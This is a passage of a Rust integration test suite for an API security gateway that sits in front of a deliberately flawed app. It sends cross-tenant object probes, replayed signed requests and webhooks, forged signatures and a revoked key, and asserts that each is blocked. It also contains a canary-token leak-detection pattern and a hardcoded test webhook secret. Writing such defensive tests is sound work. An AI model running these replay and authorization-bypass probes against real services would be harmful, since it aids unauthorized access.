    manifest_a.app.base_url = format!("http://{replica_a}");
    let mut manifest_b = env.manifest.clone();
    manifest_b.app.base_url = format!("http://{replica_b}");

    let client_a = AuditHttpClient::new(manifest_a).unwrap();
    let client_b = AuditHttpClient::new(manifest_b.clone()).unwrap();
    let tenant_alpha = &env.manifest.crypto.identities[0];
    let tenant_beta = &env.manifest.crypto.identities[1];

    // 1. Multi-Replica Stateless SIV BOLA UUID: Create record on Replica A, read immediately from Replica B
    let shared_idem = uuid::Uuid::new_v4().to_string();
    let created_on_a = client_a
        .send_signed(
            Some(tenant_alpha),
            "POST",
            "/v1/records",
            Some(&serde_json::json!({"title":"Cluster Record","classification":"INTERNAL"})),
            RequestOverrides {
                idempotency_key: Some(shared_idem.clone()),
                ..Default::default()
            },
        )
        .await
        .unwrap();
    assert_eq!(created_on_a.status, 201);
    let minted_uuid = created_on_a.decrypted_json.unwrap()["id"]
        .as_str()
        .unwrap()
        .to_string();

    let fetched_on_b = client_b
        .send_signed(
            Some(tenant_alpha),
            "GET",
            &format!("/v1/records/{minted_uuid}"),
            None,
            RequestOverrides::default(),
        )
        .await
        .unwrap();
    assert_eq!(fetched_on_b.status, 200);

    // Tenant Beta probing that exact UUID on Replica B fails SIV HMAC and receives constant-shape 404
    let bola_on_b = client_b
        .send_signed(
            Some(tenant_beta),
            "GET",
            &format!("/v1/records/{minted_uuid}"),
            None,
            RequestOverrides::default(),
        )
        .await
        .unwrap();
    assert_eq!(bola_on_b.status, 404);

    // Cross-replica Idempotency-Key conflict: reusing `shared_idem` with altered payload on Replica B -> 409
    let idem_conflict_b = client_b
        .send_signed(
            Some(tenant_alpha),
            "POST",
            "/v1/records",
            Some(&serde_json::json!({"title":"Mutated On Replica B","classification":"INTERNAL"})),
            RequestOverrides {
                idempotency_key: Some(shared_idem),
                ..Default::default()
            },
        )
        .await
        .unwrap();
    assert_eq!(idem_conflict_b.status, 409);

    // Cross-replica Nonce Replay: consume `fixed_nonce` on Replica A, replay same signed call on Replica B -> 409
    let fixed_nonce = generate_nonce_hex();
    let now_ts = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .unwrap()
        .as_secs() as i64;
    let sig_hdrs = sign_http_request(
        &tenant_alpha.ed25519_signing_key_hex,
        &tenant_alpha.key_id,
        "GET",
        "/v1/records",
        b"",
        now_ts,
        fixed_nonce,
    )
    .unwrap();
    let raw_http = reqwest::Client::new();
    let r1 = raw_http
        .get(format!("http://{replica_a}/v1/records"))
        .header("x-adamant-key-id", &sig_hdrs.key_id)
        .header("x-adamant-timestamp", sig_hdrs.timestamp.to_string())
        .header("x-adamant-nonce", &sig_hdrs.nonce)
        .header("x-adamant-content-sha256", &sig_hdrs.content_sha256)
        .header("x-adamant-signature", &sig_hdrs.signature_b64)
        .send()
        .await
        .unwrap();
    assert_eq!(r1.status().as_u16(), 200);

    let r2_replay_on_b = raw_http
        .get(format!("http://{replica_b}/v1/records"))
        .header("x-adamant-key-id", &sig_hdrs.key_id)
        .header("x-adamant-timestamp", sig_hdrs.timestamp.to_string())
        .header("x-adamant-nonce", &sig_hdrs.nonce)
        .header("x-adamant-content-sha256", &sig_hdrs.content_sha256)
        .header("x-adamant-signature", &sig_hdrs.signature_b64)
        .send()
        .await
        .unwrap();
    assert_eq!(r2_replay_on_b.status().as_u16(), 409);

    // 2. Zero-Downtime X25519 Server Key Rollover: client encrypting to `previous_server_x25519_public_key` succeeds
    let plain_bytes = br#"{"title":"Rollover Key Record","classification":"CONFIDENTIAL"}"#;
    let env_prev = encrypt_envelope(
        &tenant_alpha.key_id,
        &prev_x25519.x25519_public_hex,
        b"POST:/v1/records",
        plain_bytes,
    )
    .unwrap();
    let wire_prev = serde_json::to_vec(&env_prev).unwrap();
    let prev_sig = sign_http_request(
        &tenant_alpha.ed25519_signing_key_hex,
        &tenant_alpha.key_id,
        "POST",
        "/v1/records",
        &wire_prev,
        now_ts,
        generate_nonce_hex(),
    )
    .unwrap();
    let rollover_resp = raw_http
        .post(format!("http://{replica_a}/v1/records"))
        .header("content-type", "application/vnd.adamant-envelope+json")
        .header("idempotency-key", uuid::Uuid::new_v4().to_string())
        .header("x-adamant-key-id", &prev_sig.key_id)
        .header("x-adamant-timestamp", prev_sig.timestamp.to_string())
        .header("x-adamant-nonce", &prev_sig.nonce)
        .header("x-adamant-content-sha256", &prev_sig.content_sha256)
        .header("x-adamant-signature", &prev_sig.signature_b64)
        .body(wire_prev)
        .send()
        .await
        .unwrap();
    assert_eq!(rollover_resp.status().as_u16(), 201);

    // 3. Verified Inbound Third-Party Webhooks (`Stripe-Signature`)
    let wh_body = br#"{"event_type":"payment_intent.succeeded","amount":4900}"#;
    let wh_hmac = hmac_sha256_hex(
        b"whsec_live_9876543210abcdef9876543210",
        format!("{now_ts}.").into_bytes().into_iter().chain(wh_body.iter().copied()).collect::<Vec<_>>().as_slice(),
    );
    let stripe_hdr = format!("t={now_ts},v1={wh_hmac}");
    // Note: `flawed_api` returns 404 on unknown `/webhooks/stripe`, which `adamant-capsule` masks to RFC 9457 404 AFTER signature + replay + schema succeed, OR let's verify replay & bad HMAC & bad schema codes:
    let bad_hmac_wh = raw_http
        .post(format!("http://{replica_a}/webhooks/stripe"))
        .header("content-type", "application/json")
        .header("stripe-signature", format!("t={now_ts},v1=0000000000000000000000000000000000000000000000000000000000000000"))
        .body(wh_body.to_vec())
        .send()
        .await
        .unwrap();
    assert_eq!(bad_hmac_wh.status().as_u16(), 401);

    let bad_schema_body = br#"{"event_type":"charge","amount":100,"sneaky_extra":true}"#;
    let bad_schema_hmac = hmac_sha256_hex(
        b"whsec_live_9876543210abcdef9876543210",
        format!("{now_ts}.").into_bytes().into_iter().chain(bad_schema_body.iter().copied()).collect::<Vec<_>>().as_slice(),
    );
    let bad_schema_wh = raw_http
        .post(format!("http://{replica_a}/webhooks/stripe"))
        .header("content-type", "application/json")
        .header("stripe-signature", format!("t={now_ts},v1={bad_schema_hmac}"))
        .body(bad_schema_body.to_vec())
        .send()
        .await
        .unwrap();
    assert_eq!(bad_schema_wh.status().as_u16(), 422);

    let _first_valid_wh = raw_http
        .post(format!("http://{replica_a}/webhooks/stripe"))
        .header("content-type", "application/json")
        .header("stripe-signature", &stripe_hdr)
        .body(wh_body.to_vec())
        .send()
        .await
        .unwrap();
    // Replaying exact valid Stripe webhook on Replica B -> 409 Webhook Replay Blocked
    let replayed_wh_on_b = raw_http
        .post(format!("http://{replica_b}/webhooks/stripe"))
        .header("content-type", "application/json")
        .header("stripe-signature", &stripe_hdr)
        .body(wh_body.to_vec())
        .send()
        .await
        .unwrap();
    assert_eq!(replayed_wh_on_b.status().as_u16(), 409);

    // 4. Dynamic Caller PKI Trust-Store Hot-Reload (Live Onboarding + Live Revocation Without Restart)
    let new_partner_keys = generate_identity_keys();
    let new_partner = AuditIdentity {
        key_id: "partner-dynamic-01".into(),
        subject: "tenant-partner-dyn".into(),
        role: "member".into(),
        scopes: vec!["records:read".into()],
        ed25519_signing_key_hex: new_partner_keys.ed25519_signing_hex.clone(),
        ed25519_public_key_hex: new_partner_keys.ed25519_public_hex.clone(),
        x25519_secret_key_hex: new_partner_keys.x25519_secret_hex.clone(),
        x25519_public_key_hex: new_partner_keys.x25519_public_hex.clone(),
        seeded_resource_id: None,
        legacy_bearer_token: None,
    };
    let overlay_add = DynamicCallerTrustOverlay {
        revoked_key_ids: Vec::new(),
        identities: vec![new_partner.clone()],
    };
    std::fs::write(&callers_file, toml::to_string_pretty(&overlay_add).unwrap()).unwrap();
    trust_store.reload_from_disk().unwrap();

    let dyn_ok = client_a
        .send_signed(
            Some(&new_partner),
            "GET",
            "/v1/records",
            None,
            RequestOverrides::default(),
        )
        .await
        .unwrap();
    assert_eq!(dyn_ok.status, 200);

    // Now revoke `partner-dynamic-01` dynamically -> immediate 401 without restarting Replica A
    let overlay_revoke = DynamicCallerTrustOverlay {
        revoked_key_ids: vec!["partner-dynamic-01".into()],
        identities: vec![new_partner.clone()],
    };
    std::fs::write(&callers_file, toml::to_string_pretty(&overlay_revoke).unwrap()).unwrap();
    trust_store.reload_from_disk().unwrap();

    let dyn_revoked = client_a
        .send_signed(
            Some(&new_partner),
            "GET",
            "/v1/records",
            None,
            RequestOverrides::default(),
        )
        .await
        .unwrap();
    assert_eq!(dyn_revoked.status, 401);

    // 5. Scrape local Prometheus ops metrics listener (zero PII)
    let prom_txt = raw_http
        .get(format!("http://{metrics_addr}/metrics"))
        .send()
        .await
        .unwrap()
        .text()
        .await
        .unwrap();
    assert!(prom_txt.contains("adamant_aead_previous_key_decryptions_total 1"));
    assert!(prom_txt.contains("adamant_pki_replay_blocks_total 1"));
    assert!(prom_txt.contains("adamant_webhook_blocks_total 3"));

    let _ = std::fs::remove_file(&callers_file);
}

#[tokio::test]
async fn hybrid_pq_ca_certs_dbms_aead_and_all_or_nothing_earn_100_platinum() {
    use adamant_api_audit::client::AuditHttpClient;
    use adamant_capsule::{
        AllOrNothingStackCheck, CapsuleOpsMetrics, CapsuleRuntimeExtensions, DbUpstreamTlsConfig,
        spawn_capsule_http_gate_with_extensions, verify_all_or_nothing_stack_invariants,
    };
    use adamant_protocol::{
        CallerPqKeyEntry, DBMS_AEAD_PREFIX, PostQuantumHybridPolicy, RethinkDbPolicy,
        StorageEncryptionPolicy, ZeroizedSecretKey32, derive_dbms_column_key,
        generate_identity_keys, generate_pq_hybrid_keys, issue_client_pki_certificate,
    };
    use serde_json::Value;
    use std::sync::Arc;

    let dir = std::env::temp_dir().join(format!("capsule-pq-e2e-{}", Uuid::new_v4()));
    std::fs::create_dir_all(&dir).unwrap();

    // Boot deliberately flawed app behind adamant-capsule configured in full Hybrid-PQ + CA-Cert + DBMS-Column-AEAD mode
    let raw_flawed_url = spawn_flawed_server().await.unwrap();

    let mut gold_env = build_gold_environment("http://127.0.0.1:0", "pq_openapi.json");
    std::fs::write(
        dir.join("pq_openapi.json"),
        serde_json::to_string_pretty(&gold_env.openapi_json).unwrap(),
    )
    .unwrap();
    let openapi = OpenApiSpec::from_value(gold_env.openapi_json.clone());
    gold_env.manifest.app.openapi_sha256 = Some(openapi.canonical_sha256());

    let ca_classic = generate_identity_keys();
    let ca_pq = generate_pq_hybrid_keys().unwrap();
    let srv_pq = generate_pq_hybrid_keys().unwrap();
    let now = AuditHttpClient::now_unix();

    let mut caller_pq_keys = std::collections::BTreeMap::new();
    for id in &gold_env.manifest.crypto.identities {
        let id_pq = generate_pq_hybrid_keys().unwrap();
        let cert = issue_client_pki_certificate(
            "adamant-ca-v2",
            &ca_classic.ed25519_signing_hex,
            Some(&ca_pq.mldsa65_signing_b64),
            &id.key_id,
            &id.subject,
            &id.role,
            id.scopes.clone(),
            &id.ed25519_public_key_hex,
            &id.x25519_public_key_hex,
            Some(id_pq.mldsa65_public_b64.clone()),
            Some(id_pq.mlkem768_public_b64.clone()),
            now - 60,
            now + 3600,
        )
        .unwrap();
        caller_pq_keys.insert(
            id.key_id.clone(),
            CallerPqKeyEntry {
                mlkem768_public_key_b64: id_pq.mlkem768_public_b64.clone(),
                mlkem768_secret_key_b64: Some(id_pq.mlkem768_secret_b64.clone()),
                mldsa65_public_key_b64: id_pq.mldsa65_public_b64.clone(),
                mldsa65_signing_key_b64: Some(id_pq.mldsa65_signing_b64.clone()),
                client_certificate_b64: Some(cert.encode_header_b64().unwrap()),
            },
        );
    }

    gold_env.manifest.pq_hybrid_policy = Some(PostQuantumHybridPolicy {
        require_hybrid_pq_signatures: true,
        require_hybrid_auth_hpke_envelopes: true,
        require_ca_client_certificates: true,
        server_mlkem768_public_key_b64: Some(srv_pq.mlkem768_public_b64.clone()),
        server_mldsa65_public_key_b64: Some(srv_pq.mldsa65_public_b64.clone()),
        ca_ed25519_public_key_hex: Some(ca_classic.ed25519_public_hex),
        ca_mldsa65_public_key_b64: Some(ca_pq.mldsa65_public_b64.clone()),
        caller_pq_keys,
    });
    gold_env.manifest.storage_encryption = Some(StorageEncryptionPolicy {
        confidential_fields: vec!["title".into()],
        searchable_siv_fields: Vec::new(),
    });
    gold_env.manifest.rethinkdb_policy = Some(RethinkDbPolicy {
        enforce_table_allowlist: true,
        allowed_tables: vec!["records".into()],
        allow_changefeeds: true,
    });

    // Test --all-or-nothing fail-closed checks (rejects missing mTLS or missing vault, accepts full posture)
    let tls_no_mtls = DbUpstreamTlsConfig::new("pg.internal");
    assert!(
        verify_all_or_nothing_stack_invariants(&AllOrNothingStackCheck {
            manifest: &gold_env.manifest,
            loaded_from_secrets_file: true,
            has_server_mlkem768_secret: true,
            has_server_mldsa65_signing: true,
            has_dbms_column_key: true,
            has_external_sql_or_nosql_db: true,
            has_upstream_rethinkdb: true,
            db_upstream_tls: Some(&tls_no_mtls),
            has_read_write_dirs: true,
            has_encrypted_state_vault: true,
        })
        .is_err()
    );
    let tls_with_mtls =
        DbUpstreamTlsConfig::new("pg.internal").with_mtls_client_der(vec![vec![1, 2, 3]], vec![4, 5, 6]);
    verify_all_or_nothing_stack_invariants(&AllOrNothingStackCheck {
        manifest: &gold_env.manifest,
        loaded_from_secrets_file: true,
        has_server_mlkem768_secret: true,
        has_server_mldsa65_signing: true,
        has_dbms_column_key: true,
        has_external_sql_or_nosql_db: true,
        has_upstream_rethinkdb: true,
        db_upstream_tls: Some(&tls_with_mtls),
        has_read_write_dirs: true,
        has_encrypted_state_vault: true,
    })
    .expect("full all-or-nothing posture must pass boot invariant gate");

    let seed = ZeroizedSecretKey32::from_hex(&gold_env.server.x25519_secret_hex).unwrap();
    let col_key = derive_dbms_column_key(seed.as_bytes(), &gold_env.manifest.app.name).unwrap();
    let ops_metrics = Arc::new(CapsuleOpsMetrics::default());

    let ext = CapsuleRuntimeExtensions {
        server_mlkem768_secret_b64: Some(zeroize::Zeroizing::new(
            srv_pq.mlkem768_secret_b64.clone(),
        )),
        server_mldsa65_signing_b64: Some(zeroize::Zeroizing::new(
            srv_pq.mldsa65_signing_b64.clone(),
        )),
        dbms_column_key: Some(col_key),
        ops_metrics: Arc::clone(&ops_metrics),
        ..Default::default()
    };

    let sql_fw = PgWireFirewall::new(
        SqlFirewallConfig {
            policy: gold_env.manifest.sql_policy.clone(),
            reject_inline_literals: true,
            max_rows_per_query: 25,
            canary_tokens: vec!["CANARY_SECRET_".into()],
        },
        "127.0.0.1:9",
    );
    let _ = sql_fw.check_query("SELECT id, title, classification FROM records WHERE owner_id = $1 LIMIT 25");

    let gate_cfg = CapsuleGateConfig {
        manifest: gold_env.manifest.clone(),
        openapi,
        server_ed25519_signing_hex: gold_env.server.ed25519_signing_hex,
        server_x25519_secret_hex: gold_env.server.x25519_secret_hex,
        upstream_base_url: raw_flawed_url.clone(),
        upstream_unix_socket: None,
        internal_capability_token: None,
        allowed_fs_prefixes: vec!["/var/lib/orders-api/".into()],
        egress_proxy: Some(DomainEgressProxy::new(
            gold_env.manifest.egress_policy.clone(),
            false,
        )),
        sql_firewall: Some(sql_fw),
    };

    let gate_addr = spawn_capsule_http_gate_with_extensions(gate_cfg, ext, "127.0.0.1:0")
        .await
        .unwrap();
    gold_env.manifest.app.base_url = format!("http://{gate_addr}");

    // Run full 127-check adamant-api-audit over Hybrid PQ v=2 envelopes + ML-DSA-65 + CA Client Certs + DBMS Column AEAD
    let report = adamant_api_audit::run_full_audit(gold_env.manifest.clone(), &dir)
        .await
        .expect("run 127-check audit over Hybrid PQ stack");
    assert_eq!(report.total_checks, 127);
    assert_eq!(
        report.passed_checks, 127,
        "failed rules: {:?}",
        report
            .pillars
            .iter()
            .flat_map(|p| p.rules.iter())
            .filter(|r| !r.passed)
            .map(|r| &r.rule_id)
            .collect::<Vec<_>>()
    );
    assert_eq!(report.final_score, 100);

    // Verify flawed_api received only adm_aead_v1: ciphertext in its backing store (zero plaintext)
    let raw_flawed_dump: Value = reqwest::Client::new()
        .get(format!("{raw_flawed_url}/v1/records"))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    let newly_written_encrypted = raw_flawed_dump["items"]
        .as_array()
        .unwrap()
        .iter()
        .filter_map(|item| item.get("title").and_then(Value::as_str))
        .filter(|t| t.starts_with(DBMS_AEAD_PREFIX))
        .count();
    assert!(
        newly_written_encrypted >= 1,
        "wrapped database must store adm_aead_v1: column ciphertexts instead of plaintext"
    );
    assert!(
        ops_metrics
            .pq_hybrid_verifications_total
            .load(std::sync::atomic::Ordering::Relaxed)
            > 100
    );
    assert!(
        ops_metrics
            .dbms_fields_sealed_total
            .load(std::sync::atomic::Ordering::Relaxed)
            >= 1
    );
    let _ = std::fs::remove_dir_all(&dir);
}
